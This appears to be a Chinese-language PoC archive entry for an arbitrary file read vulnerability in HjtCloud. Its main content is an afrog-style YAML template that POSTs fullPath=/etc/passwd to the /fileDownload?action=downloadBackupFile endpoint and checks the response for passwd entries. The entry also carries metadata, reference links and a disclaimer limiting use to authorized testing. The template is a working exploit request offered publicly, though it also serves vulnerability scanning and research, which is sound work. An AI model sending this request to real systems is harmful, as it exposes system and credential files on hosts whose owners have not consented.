---
title: 'hjtcloud-arbitrary-fileread: HjtCloud Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: hjtcloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hjtcloud-arbitrary-fileread.yaml
biupoc_url: https://poc.biu.life/ti/QuMRL3MPus2veWXC6UDP9DejKH5d8BBqD8vh8LDqamWLcV4bv4BTGod7nz6YUlBoatcNbw4Pn3YDSpAz2EDs_BsH5DSreA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-arbitrary-file-read.yaml
- https://www.vulncheck.com/advisories/huijietong-cloud-video-platform-filedownload-arbitrary-file-read
- https://github.com/chaitin/xray/commit/related-to-hjtcloud
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://www.ddosi.org/afrog/
- https://github.com/Sec-Fork/POC-20241008
---

# hjtcloud-arbitrary-fileread: HjtCloud Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QuMRL3MPus2veWXC6UDP9DejKH5d8BBqD8vh8LDqamWLcV4bv4BTGod7nz6YUlBoatcNbw4Pn3YDSpAz2EDs_BsH5DSreA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hjtcloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HjtCloud 任意文件读取漏洞

## PoC

```yaml
id: hjtcloud-arbitrary-fileread

info:
  name: HjtCloud Arbitrary File Read
  author: B1anda0
  severity: high
  description: |-
    HjtCloud 任意文件读取漏洞
  tags: hjtcloud,fileread
  created: 2025/01/01

rules:
  linux0:
    request:
      method: POST
      path: /fileDownload?action=downloadBackupFile
      body: fullPath=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: linux0()
```

独立文件：[`pocs/2025/2025_hjtcloud-arbitrary-fileread-hjtcloud-arbitrary-file-read.yaml`](../../pocs/2025/2025_hjtcloud-arbitrary-fileread-hjtcloud-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hjtcloud-arbitrary-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-arbitrary-file-read.yaml
- https://www.vulncheck.com/advisories/huijietong-cloud-video-platform-filedownload-arbitrary-file-read
- https://github.com/chaitin/xray/commit/related-to-hjtcloud
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://www.ddosi.org/afrog/
- https://github.com/Sec-Fork/POC-20241008
